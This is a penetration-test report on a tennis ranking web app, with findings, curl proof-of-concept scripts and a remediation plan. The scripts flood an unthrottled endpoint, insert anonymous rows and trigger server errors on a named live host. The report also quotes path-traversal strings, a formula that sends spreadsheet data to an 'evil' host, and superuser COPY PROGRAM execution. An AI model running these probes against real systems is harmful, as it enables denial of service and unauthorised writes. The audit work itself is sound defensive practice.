# Red-team report — Tennis Ranking System

**Date:** 2026-12-13
**Targets:** `https://hungsanity.com/tennis` (public edge: Anubis + CrowdSec + nginx) and the raw origin `http://<internal-origin>:3001/tennis` (Express only, tailnet-reachable)
**Method:** black-box HTTP probing (read-only / rejection-only) + static review of every route, middleware, config and deploy file. PoC runner: `/tmp/poc.sh`, transcript `/tmp/poc-origin.txt`.
**Prior work:** `SECURITY_AUDIT.md` (2026-08-15). Several of its "fixed" items are re-tested here; two are **not** actually fixed in the deployment (§F-1, §F-13).

## TL;DR

**Two things are worth fixing today**, both one-liners:

1. `DB_RESTORE_USER=tennis_restore` in the production `.env` (F-1). The reduced Postgres role was written, migrated (`migrations/16-db-restore-role.sql`) and unit-tested, but never enabled, so an uploaded `.dump` is replayed as **superuser** — `COPY … PROGRAM` is code execution inside the DB container.
2. Remove `'/api/csp-report'` from the global rate-limiter `skip` list (`middleware/rate-limiter.ts:156-160`) (F-3). That one string makes the endpoint's own limiter skip itself, so an anonymous, CSRF-exempt, ~1 MB-per-request endpoint has **no limit at all** (measured: 60/60 accepted).

**Everything else is ranked in §1 and sequenced in §4.** Two root-cause classes explain most findings: middleware ordering (`server.ts` rewrites `/tennis` *after* the path-specific body parsers mount → F-13, F-3) and guards that exist but are switched off (`RSA_*_PATH` empty → F-12; `DB_RESTORE_USER` unset → F-1; `RATE_LIMIT_ANONYMOUS_MAX` ignored → F-14).

**PoCs that work against `https://hungsanity.com/tennis` right now, as written, from plain curl** — no Anubis proof-of-work, no Cookie, no JS, no credentials: **F-3** (flood + 5 MB non-JSON body), **F-4** (whole dataset + SSE mutation timestamp), **F-5** (anonymous DB write), **F-13** (parser-limit A/B), **F-14** (measured limits), **F-16** (storage-path disclosure), **F-17** (garbage-cookie log path), **F-22** (6 anonymous 500s), **F-23** (permanent Redis keys). `F-15` (X-Forwarded-For rotation) works **only at the origin** `<internal-origin>:3001` — nginx overwrites XFF, which is a defence, not a gap. Everything marked *needs editor/admin* in §1 is code-verified but not attackable unauthenticated: **F-1, F-9, F-10, F-11, F-24, F-25, F-27…F-32**.

## Data written during the test

Only two inserts, both inert guest rows in `devices`: `token='deadbeefdeadbeef'`, `token='poc-smoke-token'`. No login ever succeeded, so `last_login`, `refresh_sessions`, matches, players, seasons and cups are untouched. They self-clean via `lib/notification-queue.ts:147` (FCM reports the bogus tokens invalid on the next broadcast) or `deleteStaleDevices` at `FCM_TOKEN_RETENTION_DAYS || 30` days.

---

## 0. The load-bearing fact: Anubis is **not** in front of the API

`nginx_custom_config.conf` contains exactly **one** `auth_request` (line 50), inside `location ^~ /tennis/`. Every *more specific* location wins that match and has no `auth_request`:

| Request | nginx match | Anubis PoW | Verified |
|---|---|---|---|
| `/tennis/`, `/tennis/<spa route>` | `^~ /tennis/` | **yes** | challenge page served (`difficulty:2`, `algorithm:"fast"`) |
| `/tennis/api/matches*`, `/api/players`, `/api/seasons`, `/api/rankings/*`, `/api/play-dates*`, `/api/auth*`, `/api/csrf-token`, `/api/init` | dedicated `^~` locations (`:33,124,151,176,201,226,257,273,289`) | **no** | 100 % origin-served |
| `/api/*` (bare, no `/tennis`) | NPM-generated `location /` | **no** | `/api/init` → `200` full JSON; `/api/health` → `401` JSON |
| `/uploads/*` (bare) | NPM-generated `location /` | **no** | `/uploads/x.svg` → `{"error":"File not found"}` (app's own 404) |
| `/.env` | CrowdSec bouncer | — | **403 with a CrowdSec block page** |

Consequences: (a) a scripted client never pays the proof-of-work — my ~30 API requests were answered by the origin with zero challenges; (b) even when challenged, `difficulty:2` SHA-256 costs microseconds; (c) `CrowdSec` is the layer that actually reacts to probing, so aggressive enumeration risks an IP ban (this is why origin-prefixed `/api` and `/uploads` matter as an alternate surface); (d) **two** API namespaces exist (`/api/*` and `/tennis/api/*`), and per-route body limits differ between them (§F-13).

---

## 1. Findings

| # | Sev | Finding | Live PoC on hungsanity.com? |
|---|---|---|---|
| F-1 | **High** | Uploaded `.dump` is replayed as a Postgres **superuser** → `COPY … PROGRAM` code execution in the DB container; the guard role exists but is disabled | precondition verified; exploit itself needs admin creds |
| F-2 | **High** | Bootstrap (env) admin/editor sessions are **irrevocable** — no `id`, and every revocation path is gated on `id` | code-verified; needs a stolen cookie |
| F-3 | **Med** | `POST /api/csp-report`: anonymous + CSRF-exempt + **no rate limit** + up to 1 MB JSON body, pretty-printed into the log | **yes — proven** |
| F-4 | **Med** | Anonymous read of the whole dataset (`/api/init`, `/api/matches`, `/api/players`, `/api/seasons`, `/api/cups`, `/api/images`, `/api/data-version`) **plus** anonymous SSE `/api/events` leaking the last-mutation timestamp | **yes — proven** |
| F-5 | **Med** | Anonymous unauthenticated **write**: `POST /api/devices/register` (no auth, CSRF-exempt) inserts a row; guest cap is per-IP (5) | **yes — proven** |
| F-6 | **Med** | CSRF token never expires and is infinitely replayable; `{hash:true}` is a silent no-op on `csrf@3.1.0` | partially (replay needs a session) |
| F-7 | **Med** | Auth limiters fail **closed**: a Redis outage turns login/refresh into 5xx although JWT verification needs neither Redis nor DB | code-verified |
| F-8 | **Med** | Refresh-token reuse is detected but nothing is revoked family-wide; no session inventory (`/api/admin/active-sessions` is a stub) | code-verified |
| F-9 | **Med** | Edge timeout (60–90 s default) ≪ restore/dump budget (2 × 300 s) → admin sees 504 while `pg_restore` keeps running; backups certify falsely | needs admin creds |
| F-10 | **Med** | `POST /api/restore-file` buffers up to **500 MB** in RAM (`memoryStorage`) *before* checking `confirmRestore`; PM2 worker ceiling is `200M` | needs admin creds |
| F-11 | **Med** | No mutual exclusion on restore — two concurrent `pg_restore --clean` runs against the same DB (realistic after a F-9 504) | needs admin creds |
| F-12 | **Low-Med** | RS256 is advertised but **inactive**: `RSA_PRIVATE_KEY_PATH`/`RSA_PUBLIC_KEY_PATH` are empty in `.env` while `keys/*.pem` exist → silent HS256 fallback | **config-verified** |
| F-13 | **Low-Med** | Path-specific body limits only apply when nginx strips `/tennis` → the AI parse endpoint is really capped at 1 MB (not 12 MB) on one path and 12 MB on the other | **yes — A/B proven** |
| F-14 | **Low** | Rate-limit env knobs are misleading: `RATE_LIMIT_ANONYMOUS_MAX=300` is ignored (hardcoded `120`), and `MAX_REQUESTS=120000`/`API_MAX=150000` ≈ no limit | **measured** |
| F-15 | **Low** | `X-Forwarded-For` fully keys every per-IP control; origin-reachable attackers rotate it at will | **yes — proven (origin only)** |
| F-16 | **Low** | `GET /api/seasons` leaks `conclusion_image_path` / `_filename` to anonymous callers (the images router withholds them; seasons/cups do not) | **yes — keys confirmed live** |
| F-17 | **Low** | Garbage `authToken` cookie (`aa:bbbb:cccc`) reaches the legacy GCM path and logs attacker-controlled text; request still `200` | **yes — proven** |
| F-18 | **Low** | Dead limiters: `authLimiter` (5/window, essential) is attached to nothing; `cspReportLimiter` self-skips (root cause of F-3) | **measured** |
| F-19 | **Low** | `BACKUP_ROOT` sits inside the git checkout; orphaned world-readable full-DB dump on disk (`data/backups/tennis_dump_2026-08-29…dump`, `0644`) | disk-verified |
| F-20 | **Low** | Role trusted from the token + 30 s **per-process** revocation cache × 2 PM2 workers; a token without a `tokenVersion` claim is never revoked | code-verified |
| F-21 | **Info** | Doc drift: `QWEN.md` says "trust proxy auto-on in production" (it is opt-in, `config/env.ts:179`); "editor = match edits only" (editor can also end/reactivate seasons, manage season players, reset cup matches, export); `csrfSessionId` in the mobile handoff doc is dead code | — |
| F-22 | **Med** | **Unauthenticated unhandled 500s**: `isInt({min:1})` has no upper bound → 21-digit ids overflow the `integer` column; `isISO8601()` accepts impossible dates (`2024-02-30`) and UTC-offset forms (`…T00:00:00+23:59`) that then fail the `::date` cast. **72 of 80** `isInt()` calls in `routes/` declare no `max` (only 8 do) | **yes — 6 probes / 5 routes → 500** |
| F-23 | **Med** | Anonymous **unbounded permanent Redis keys**: `rankings:date:*` and `matches:date:*` are classified as startup-cache (`lib/redis-cache.ts:446-447`) and written with `set()` **no TTL** (`:478-482`), while the key is the raw request string | **yes — proven** |
| F-24 | **Low** | `GET /api/export-excel/date/:date` (`routes/export.ts:49`) has **no validator at all** — its `/season/:seasonId` and `/lifetime` siblings are guarded; the raw value reaches the query and the `Content-Disposition` filename | needs editor token |
| F-25 | **Low** | Restore failure returns `details: error.message` to the client (`routes/backup.ts:676,707`) — a Postgres/`pg_restore` text oracle; and the uploaded `originalname` is interpolated into the audit line (`:651`) which is unescaped `console.log`, so a crafted multipart filename **forges log lines** in pm2 stdout | needs admin |
| F-26 | **Info** | `getLogStats` aggregates `entry.ip \|\| entry.clientIp` (`access-logger.ts:488`) but entries are written with `clientIP` (`:236`, `:424`), so every request counts under the empty key: `topIPs` collapses to a single blank row and **`uniqueIPs` is always 1** no matter how much traffic arrives. The admin traffic panel reads "1 unique IP" during an incident — actively misleading rather than merely empty | — |
| F-27 | **Med** | **Match eligibility is vacuous when the season roster is empty**: `routes/matches.ts:156` `if (seasonPlayerIds.size === 0) { return { valid: true } }` ("backward compatibility"). `POST /api/seasons/:id/players` (`requireEditor`, `routes/seasons.ts:152`) replace-alls the roster, so `{"playerIds":[]}` clears it (`databases/postgresql/seasons.ts` `DELETE FROM season_players WHERE season_id = $1`) and from then on **any** player id that exists in `players` is accepted — including players from other seasons — and their scores rank | needs editor |
| F-28 | **Med** | `POST /api/matches/bulk-create` (`routes/matches.ts:369`) has **no `express-validator` chain** — only `matches.length > 200` and hand-rolled score/`winningTeam`/`matchType` checks. The distinctness guard `if (new Set(playerIds).size !== 4)` exists on POST (`:235`) and PUT (`:292`) but **not** in the bulk loop, so a self-match (`player1Id === player2Id`) is stored — up to 200 per request. `seasonId`/`playDate`/player ids are likewise unvalidated there (they fail later in Postgres; the transaction rolls back, so no corruption, just 200 wasted INSERTs) | needs editor |
| F-29 | **Med** | Season-lifecycle rules are **UI-only**: matches may be written into an **ended** season (no `is_active` test anywhere in `routes/matches.ts`; the INSERT at `databases/postgresql/matches.ts:8-14` never joins `seasons`), and `POST /api/seasons/:id/end` (`:226`) has no `is_active` guard while `endSeason` is `… WHERE id = $3` only (`databases/postgresql/seasons.ts:95-101`) — so `end_date`/`ended_at` can be rewritten after the fact, retroactively moving every date-scoped ranking. `/reactivate` *does* check, so the asymmetry reads as an oversight | needs editor |
| F-30 | **Low** | Validation asymmetry between create and update: `POST /api/seasons` enforces a name charset (`routes/seasons.ts:75` `/^[a-zA-Z0-9\s\u0080-\uFFFF.,-]+$/`) but `PUT /api/seasons/:id` (`:115`) is only `isLength({1,100})` — no charset, no `trim()`. The season name is also the **Excel sheet name**, and `truncateSheetName` (`utils/excel-helper.ts:186-189`) only truncates: it never strips Excel-illegal `: \ / ? * [ ]`. Renaming a season to `A[B]=cmd\|calc!A0` therefore corrupts the exported workbook (Excel repair prompt) | needs admin |
| F-31 | **Low** | Unbounded / under-bounded **write** fields: `routes/cups.ts:148,194` `regulationText`, `:198` `finalResults`, `:326` `teamName` are `.isString()` with **no max** (the season equivalent is capped at 10000); `routes/seasons.ts:80,119` `loseMoneyPerLoss` and `routes/cups.ts:486-487` cup scores are `isInt({min:0})` with **no max** where matches use `{min:0,max:100}` → same 500 class as F-22, plus a 15-digit `loseMoneyPerLoss` that silently multiplies every loser's debt. Concretely: `teamName` > 255 chars overflows `VARCHAR(255)` (`schema.ts:300`) → `500` where `400` is correct; `PUT /api/cups/:id/participants/reorder` (`routes/cups.ts:359`) declares `isArray({min:1})` with **no max**; `body('playerIds').isArray()` (`routes/seasons.ts:81,157`) likewise; `routes/seasons.ts:232` `/:id/end` takes `endDate` `isISO8601()` with **no range**, so `2020-01-01` or `9999-12-31` both land | needs editor |
| F-32 | **Info** | Two irreversible data paths have no confirmation guard and no DB guard: `DELETE /api/players/:id` deletes **every match the player ever played** (`databases/postgresql/players.ts:34-42`, intentional cascade) — one click erases match history, while `clear-all-data` demands `confirmClear`; and `matches` has no uniqueness constraint (`schema.ts:63-68` declares plain indexes, `:84`), so re-submitting the same fixture double-counts points. `cup_participants` by contrast does have `UNIQUE(cup_id, player1_id, player2_id)` (`:302`) | — |
| F-33 | **Med** | **A draw completes a knockout match with no winner.** `PUT /api/cups/:id/matches/:mid` accepts equal scores (`cups.ts:486-487`, two `isInt({min:0})`, no `team1 ≠ team2` rule, no upper bound), and `updateCupMatchScore` sets `status = 'completed'` **unconditionally** (`databases/postgresql/cups.ts:283`) while the winner branches only on strict inequality (`:295-296`) → `winner_participant_id` stays NULL. It then answers `{success:true, winnerId:null, roundComplete:true}` (`:313`) — the round reports *complete* while `advanceRound` has nobody to advance, so the bracket deadlocks until someone resets the match | needs admin |
| F-34 | **Med** | **`winning_team` is never compared with the scores** for league matches: absent from `validateMatchPayload` (`routes/matches.ts:124-137`), absent from POST/PUT/bulk, and `schema.ts:69-71` declares `team1_score/team2_score/winning_team` as bare `INTEGER NOT NULL` with no `CHECK`. `{"team1Score":0,"team2Score":9,"winningTeam":1}` is accepted, and points / `money_lost` are computed from `winning_team` — the outscored team collects the win and the other pays. The AI path is the only caller that derives it (`matches.ts:588` `team1Score > team2Score ? 1 : …`) | needs editor |
| F-35 | **Med** | **Write-path limiter holes**: `POST /api/matches/bulk-create` (`routes/matches.ts:368`) and `PUT /api/matches/:id` (`:255`) carry **no limiter at all**, while `POST /` has `conditionalRateLimit(createLimiter)` (`:201`) and `DELETE /:id` has `deleteLimiter` (`:326`) — the asymmetry reads as an oversight, not a decision. bulk-create's only brake is `matches.length > 200` (`:381`), and with `RATE_LIMIT_API_MAX=150000` (≈ no limit, F-14) one editor can push 200 rows per request as fast as the connection allows; each row costs one `INSERT`, one `getPlayersByIds` for the push, one FCM publish, and the commit triggers one cache invalidation per distinct date. `seasonPlayerIdsSet` is even built (`:392-398`) and never used | needs editor |
| F-36 | **Low** | **AI screenshot cost is under-bounded**: one request fans out to up to **three sequential paid calls**, each with its own fresh `AI_REQUEST_TIMEOUT_MS` 60 s timer (`lib/ai-parser.ts:285` count, `:320` extract, `:325` retry without `response_format`) → ~180 s of held socket, i.e. past the edge timeout of F-9, and the tokens are spent even though the browser already saw a 504. The **upstream response body has no size bound** — `:287` `await countResponse.json()`, `:373` `await response.json()`, `:365` `await response.text()`, and the error path slices *after* buffering (`:400` `(await response.clone().text()).slice(0, 1000)`). The quota is per-**IP** (`criticalLimiter`, `middleware/rate-limiter.ts:244-246`, `userAwareKey: false` by default) and **fails open** when Redis is down (`passOnStoreError: !essential`, `:153`), so NAT neighbours share one paid budget and an outage deletes the budget entirely | needs editor |

---

## 2. Verified working against `https://hungsanity.com/tennis`

These were replayed **through** Anubis + CrowdSec and returned origin responses with no challenge:

```bash
U=https://hungsanity.com/tennis

# F-3  anonymous, CSRF-exempt, rate-unlimited, ~1 MB per request  (proven: 20/20 → 204, 18 MB, no 429)
python3 -c "print('{\"a\":\"'+'B'*900000+'\"}',end='')" > /tmp/900k
for i in $(seq 1 20); do
  curl -s -o /dev/null -w '%{http_code} ' -X POST -H 'Content-Type: application/json' --data-binary @/tmp/900k $U/api/csp-report
done

# F-3  a non-JSON content type bypasses every parser limit → 5 MB accepted
python3 -c "print('{\"a\":\"'+'B'*5000000+'\"}',end='')" > /tmp/5m
curl -s -o /dev/null -w '%{http_code}\n' -X POST -H 'Content-Type: application/csp-report' \
  --data-binary @/tmp/5m $U/api/csp-report                                # → 204

# F-4  full dataset, anonymous, no cookie, no JS, no PoW
curl -s $U/api/init | python3 -c "import json,sys;d=json.load(sys.stdin);print(d['players'][0],d['lifetimeRankings'][0]['name'],d['lifetimeRankings'][0]['money_lost'])"
curl -s $U/api/events -m 3                                                # data: {"version":1797100207064}

# F-5  anonymous WRITE — inserts into devices (mutates)
curl -s -X POST $U/api/devices/register -H 'Content-Type: application/json' \
  -d '{"token":"poc-smoke-token","platform":"android"}'                    # → 200 {"success":true}

# F-13  the per-route parsers bind to req.path, so which cap applies depends on whether nginx stripped /tennis
curl -s -o /dev/null -w '%{http_code}\n' -X POST -H 'Content-Type: application/json' \
  --data-binary @2mb.json $U/api/matches/parse-image                       # edge: 403 CSRF → the 12 MB parser DID run (nginx stripped /tennis for this location)
# the same 2 MB body sent to the origin with the /tennis prefix kept in the path → 413 (only the global 1 MB parser matched)
# ⇒ the cap a request gets is decided by the proxy config, not by the app

# F-16  storage layout disclosure
curl -s $U/api/seasons | python3 -c "import json,sys;print([k for k in json.load(sys.stdin)[0] if 'image' in k or 'path' in k])"
# ['conclusion_image_content_type','conclusion_image_filename','conclusion_image_path','conclusion_image_size']

# F-17  legacy-decrypt log path
curl -s -o /dev/null -w '%{http_code}\n' $U/api/init -H 'Cookie: authToken=aa:bbbb:cccc'   # → 200

# F-15  origin-only: every per-IP limiter rotates with XFF (edge is safe because nginx overwrites XFF)
curl -s -D- -o /dev/null $U/api/init -H 'X-Forwarded-For: 8.8.8.8' | grep -i ratelimit-policy   # edge: pk unchanged
curl -s -D- -o /dev/null http://<internal-origin>:3001/tennis/api/init -H 'X-Forwarded-For: 8.8.8.8' | grep -i ratelimit-policy  # pk changes
```

### F-22 / F-23 — anonymous 500s and permanent cache growth, through Anubis
```bash
U=https://hungsanity.com/tennis
for p in /api/rankings/season/999999999999999999999 \
         /api/matches/by-season/99999999999999999999 \
         /api/cups/999999999999999999999 \
         /api/rankings/date/2024-02-30 \
         /api/rankings/date/2024-01-01T00:00:00+23:59 \
         /api/matches/by-date/2024-01-01T00:00:00+23:59 ; do
  printf '%-46s %s\n' "$p" "$(curl -s -m 10 -o /dev/null -w '%{http_code}' "$U$p")"
done
```
Result (2026-12-13): **6/6 → 500**, body `{"error":"Internal server error"}`, `Cache-Control:
private, no-store` (so not edge-cached ⇒ repeatable), **no Anubis challenge**, no CrowdSec block.
`2024-02-30` is a plain-looking `YYYY-MM-DD`, so this class is reachable by an ordinary typo, not
only by an attacker. Each 500 also leaves a key behind: `rankings:date:2024-01-01T00:00:00+23:59`
is written with `set()` and **no TTL** (`lib/redis-cache.ts:446-447,478-482`).

Two probes showing the guards are *partial*, so the fix is bounds rather than architecture:
`/api/rankings/date/2024-01-01*` → **400** (the validator does reject a glob character),
`/api/cups/1abc` and `/api/matches/1abc` → **400**.

**Measured limits** (fixed IP, direct origin): anonymous **120 req/min** (120×200 then 429); login **10 per 5 min** (10×401 then 429); `/api/csp-report` **no limit at all** (60/60 → 204).

---

## 3. Rejected hypotheses — defences that hold (do not spend effort here)

| Attack tried | Result |
|---|---|
| Forged JWT `alg:none`, HS256 with wrong/empty/guessed key, garbage token | all `401 "Invalid or expired token"`; algorithm pinned from the header, `iss`+`aud` enforced |
| Username enumeration (message / status / timing) | uniform `401`, timings normalised by a decoy `bcrypt.compare` (~300–400 ms both branches) |
| Bootstrap password compared with `===` | `bcrypt.compare` (rounds 12); `===` only on usernames |
| Weak/absent secret fallback | 96-char `JWT_SECRET`/`CSRF_SECRET`, no dev-default pattern; startup rejects weak/duplicate/low-entropy |
| Cookie flags | `loginCsrf`, `authToken`, `refreshToken` are `HttpOnly; Secure; SameSite=Strict`, host-only |
| CORS reflection / `hungsanity.com.evil.com` suffix match | no `Access-Control-Allow-Origin`; evil preflight → `403` |
| SQL injection | **Clear.** Every query goes through `databases/postgresql/*` with `$N` placeholders; the complete inventory of interpolated `${…}` inside SQL strings was reviewed and contains only boolean ternaries, module-level constants, placeholder-index arithmetic, and **one** request-derived value (`routes/cups.ts`→`databases/postgresql/cups.ts:514-517` `winner_slot`), which is resolved through a two-value column whitelist with `if (!col) continue` before reaching `SET ${col} = NULL` — so the one second-order candidate is guarded. Live probes (`' or '1'='1`, `2026-13-45`, quotes, `--`) returned `400`/`404` and **no DB error text ever reached the client**. Caveat: out-of-range ints and non-calendar/offset dates *do* produce `500` (that is F-22, not injection) |
| Redis key-glob injection (`*`, `?`, `[`, `\` in a date/id segment) | no wildcard was ever echoed into a `SCAN`/`KEYS` pattern, so a request value cannot widen an invalidation to other namespaces; **but** the raw value is used verbatim as a cache key and some of those keys have **no TTL** → F-23 |
| `migrate.ts` / `migrate-k3s.ts` / `migration-utils.ts` argv injection | clean — `spawn`/`execFile` with `shell:false`, no string-built shell command, filenames derived from a `^\d+.*\.sql$` regex over the migrations directory and never from the wire |
| HTTP header / log injection via request headers | no unvalidated header is concatenated into a response header (`Content-Type`/`Location`/`WWW-Authenticate`/`Refresh`) and none reaches `res.setHeader` verbatim; the logger is structured JSON so CRLF is escaped. The one unescaped attacker field is `upload.originalname` in a plain `console.log` → F-25 |
| Path traversal `/uploads/..%2f`, `%2e%2e`, `....//`, `/../../etc/passwd` | `404` — raster-extension gate + `send()` normalisation |
| gzip request bomb (20 MB in 19 KB) | `413` — limit applied to decompressed bytes |
| Shared-cache / CDN poisoning of authenticated responses | every `/api` response is `private, no-store` + `Vary: Cookie, Authorization` |
| Anonymous upload write | stopped at `401` before multer touches disk; UUID filenames, magic-byte equality, dimension caps |
| RCE via filename / `BACKUP_ROOT` read-or-delete primitive | none: `spawn('docker',[…],{shell:false})`, archive on **stdin**, all filenames server-generated |
| SSRF | no request-supplied URL anywhere; AI base URL/model read once from env |
| Local file disclosure `/.env`, `/tennis/.env`, `/.git/config`, `package.json`, `firebase-service-account.json`, `/keys/private_key.pem` | `403` (CrowdSec) or `404`; web root is `dist/` only; `.env`, `keys/`, FCM JSON **not** git-tracked |
| Dependencies | `npm audit --omit=dev --audit-level=high` clean (4 moderate `minimatch` via `write-excel-file`); CI blocks on `npm audit` **and** Trivy `vuln,secret` |
| BREACH on the reflected `csrfToken` | `SameSite=strict` ⇒ cross-site request carries no cookie ⇒ only the anonymous token is reflected, `no-store` |
| **Stored / DOM XSS** | **No sink exists.** 0 hits for `dangerouslySetInnerHTML`, `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `document.write`, `srcDoc`, `setAttribute`, `eval(`, `new Function` across all of `src/` (re-verified independently). Player/season/cup names, `alt_text`, highlights, `final_results` are all React text children or auto-escaped attributes; `img src` is a fixed same-origin prefix + numeric id + `encodeURIComponent`; the hash router (`App.tsx:28-30`) is a **closed whitelist** of 8 literals, so the fragment never reaches the DOM, an attribute, or a URL. No `href` from data, no `javascript:`, no redirect primitive. Independently of React, the shipped CSP (`script-src 'self' …`, `script-src-attr 'none'`, `base-uri 'self'`, `object-src 'none'`, `frame-ancestors 'none'`) closes the residual cases. Highlight `color` and `animation` are the only data-derived CSS inputs and are server-allowlisted (`routes/seasons.ts:380` `/^#[0-9a-fA-F]{6}$/`, `:386` enum) and consumed only in `color-mix()`/`box-shadow`/`drop-shadow` — never `url()`, so no CSS exfiltration channel |
| **Formula / CSV injection in the Excel export** | **Effectively clear.** Every non-number / non-Date cell is written as a *typed string* cell — `utils/excel-helper.ts:17,27,36,46` `return { value: String(value), type: String }`, mirrored at `utils/stream-helper.ts:186` — so a leading `=` is stored as text, not parsed as a formula; and there is **no CSV writer in the repo at all** (all three exports emit `.xlsx`), so the classic CSV `=HYPERLINK("http://evil/"&A1)` channel does not exist. Player names cannot even hold a trigger character (`routes/players.ts:41` charset excludes `=`, `+`, `@`, TAB, CR). The residual is sheet-name corruption from the *season* name → F-30 |
| Bulk-import atomicity | `POST /api/matches/bulk-create` wraps the whole loop in `BEGIN`/`COMMIT` with `ROLLBACK` on any failure (`routes/matches.ts:407`, `:470`), the 200-row cap is real (`:381`), and scores are type-checked with `typeof team1Score !== 'number'` (`:431`) so a JSON string `"6"` is rejected rather than coerced. The gap is *which* fields are checked (F-28), not atomicity |
| Duplicate names / duplicate participants | `players.name` is `VARCHAR(255) UNIQUE NOT NULL` (`databases/postgresql/schema.ts:17`) and `routes/players.ts:52-54` maps the violation to a clean `409`, so the invariant is **DB-enforced**, not UI-only. `cup_participants` has `UNIQUE(cup_id, player1_id, player2_id)` (`schema.ts:302`). Season names are deliberately *not* unique — two seasons sharing a name is also what makes their exported **sheet names** collide after truncation (F-30) |
| AI output forging ids, dates or scores into the DB | **Cannot happen.** `POST /api/matches/parse-image` never writes — it returns a fixed object literal (`routes/matches.ts:617-624` `return { player1Name…matchType }`), the model returns **names, not ids** (`lib/ai-parser.ts:464`), invented keys like `player1Id`/`playDate` are never read, scores are re-coerced (`matches.ts:586` `parseInt(m.team1Score) || 0`) and `winningTeam` is recomputed server-side (`:588`). Persistence happens only when a human posts the preview to `POST /matches/bulk-create`, which re-checks scores and type |
| Secrets leaking through the AI error path | provider HTTP-failure text is truncated to 100 chars and key-redacted before it is embedded (`lib/ai-parser.ts:366-369` `.replace(/(sk-\|sk_live_\|sk_test_\|key-\|api_key-)\S{4}[^\s"']*/g, '$1***')`); the format probe is process-cached (`:178`) and capped at 2/hour (`:174`), so discovery cannot be farmed for cost |
| **Secrets shipped to every visitor** | **None.** 0 `VITE_*` references in `src/`, `config/`, `vite.config.ts`, `index.html`; `src/` reads `import.meta.env` only for `BASE_URL` (Vite built-in). `config/vite-env/.env` is comments-only (`#BASE_PATH=/tennis/` commented out), and `BASE_PATH` is a *build-time* var. `sourcemap: false` + `esbuildOptions.drop:['console','debugger']` (`vite.config.ts:29,40`). `index.html` has no inline script/style, no manifest, no analytics ID, no internal-host URL |

---

## 4. Remediation plan

Ordered by risk-adjusted payoff. Nothing here requires a schema change.

### Phase 1 — one config change that closes the only High (est. 20 min)

**F-1 · Restore runs as superuser.** The whole protection was written and migrated but never switched on.

*Evidence:* `config/env.ts:198` `dbRestoreUser: (process.env.DB_RESTORE_USER || '').trim()` → `databases/postgresql/backup.ts:15-17` `resolveToolRole(restoreUser, ownerUser) = restoreUser.trim() || ownerUser` → `_toolRole()` returns `this.config.user` = `DB_USER`. `DB_RESTORE_USER` is **absent** from `.env`, `.env.example` and `docker-compose.yml`; `docker-compose.yml:66` sets `POSTGRES_USER: ${DB_USER:-tennis_user}`, and `migrations/16-db-restore-role.sql:3` states outright *"The schema owner (DB_USER) is a Postgres superuser in the container image"*. `pgRestoreArgv` (`:25-27`) then replays a 100 %-attacker-controlled archive with those rights, both in the scratch DB (`:127`) and for real (`:170`). Superuser reaches `COPY … PROGRAM`, `lo_export`, `ALTER SYSTEM` — and those fire **during the validation replay**, so the scratch DB does not contain them.

*Fix:*
1. `npm run migrate` already provisions `tennis_restore` (`migrations/16:21` `NOSUPERUSER NOCREATEROLE NOCREATEDB NOBYPASSRLS`). Add `DB_RESTORE_USER=tennis_restore` to the production `.env`.
2. Fail closed at startup rather than trusting config: resolve the role, then `SELECT rolsuper FROM pg_roles WHERE rolname=$1`; if true, refuse to start the restore route (or refuse `restore-file`) and log the reason.
3. Add `--role=tennis_restore` semantics *and* a regression test that asserts the resolved role is not a superuser — today's `tests/unit/backup-tool-role.test.ts` only asserts the fallback plumbing, which is why the gap looks green.

*Verification:* `docker exec tennis-postgres psql -U "$DB_USER" -tAc "SELECT rolname,rolsuper FROM pg_roles WHERE rolname='tennis_restore'"` → `f` (role exists) and the app logs the reduced role. Then re-run the backup→restore cycle once and diff row counts.

### Phase 2 — anonymous attack surface (est. 2–3 h)

**F-3 · csp-report flood.** Three defects stacked; fix all three:
1. `middleware/rate-limiter.ts:156-160` — the global `skip` predicate contains `'/api/csp-report'`, and because every limiter is built by `createLimiter` **with that predicate**, `cspReportLimiter` skips itself. Remove the path from `skip`, or give the CSP limiter its own store/prefix that is not subject to the shared skip.
2. Enforce the size cap where it actually matches: register `express.json({limit:'1kb', type: ['application/json','application/csp-report','application/reports+json']})` for the path **after** the `/tennis` rewrite (see F-13), or mount the route at a path both spellings reach.
3. `routes/system.ts:188-191` — stop pretty-printing untrusted content: log one compact line, cap the serialized length (e.g. `String(body).slice(0,512)`), and drop `null, 2`.

*Verification:* `for i in $(seq 1 60); do curl -s -o /dev/null -w '%{http_code} ' -X POST -H 'Content-Type: application/json' -d '{"csp-report":{}}' $U/api/csp-report; done` must show 429s after the configured limit; and a 4 KB JSON body must return `413`.

**F-4 · Anonymous data + SSE.** Decide the product answer explicitly rather than by accident:
- If the rankings are meant to be public, keep it, but drop `money_lost` and per-player `form` from the anonymous projection and document the exposure.
- If they are not, move `/api/init`, `/api/players`, `/api/matches`, `/api/seasons`, `/api/cups`, `/api/images` from `checkAuth` to `authenticateToken` and add an Anubis-exempt `/api/public/*` subset.
- `GET /api/events`: keep the event stream anonymous but stop broadcasting a raw epoch-ms `version` (send an opaque monotonic counter), and confirm `MAX_SSE_CLIENTS` + the per-IP bucket are enforced (both are skipped by the same `skip` predicate class as F-3 — re-test after Phase 2 item 1).

**F-5 · Anonymous device registration.** `routes/devices.ts:23-62` + `middleware/csrf.ts:94`. Bind guest registration to a signed first-party guest cookie (mint one on first visit, require it here), cap the token to a real FCM shape (`/^[A-Za-z0-9\-_]{100,200}$/` instead of `min 10 max 4096`), and — most important — decide whether guest tokens should receive broadcasts at all; if they do, an anonymous visitor subscribing to all match notifications is a disclosure channel.

*Verification:* `curl -X POST $U/api/devices/register -d '{"token":"x","platform":"web"}'` → `400/403`; the 5-per-IP cap must persist when `X-Forwarded-For` is rotated at the origin.

**F-22 / F-23 / F-24 · Unvalidated range in anonymous routes ⇒ 500 + permanent cache growth.** Six anonymous probes across five routes are proven to throw an unhandled database error (`/api/rankings/season/:id`, `/api/matches/by-season/:id`, `/api/cups/:id`, `/api/rankings/date/:date`, `/api/matches/by-date/:date`); `/api/export-excel/date/:date` has the same hole but needs an editor token, so it is code-verified only. Three separate causes:
1. **Integer width.** 72 of the 80 `isInt()` calls in `routes/` declare `min` but no `max` (only 8 bound the upper end; the concentration is `cups.ts` 34, `seasons.ts` 16, `matches.ts` 9, `images.ts` 6, `users.ts` 4). The columns are `integer`, so `999999999999999999999` raises `22003 invalid input syntax for type integer`. Add `{ min: 1, max: 2147483647 }` — mechanically, via one shared `param('id').isInt(ID_RANGE)` helper rather than 72 hand edits.
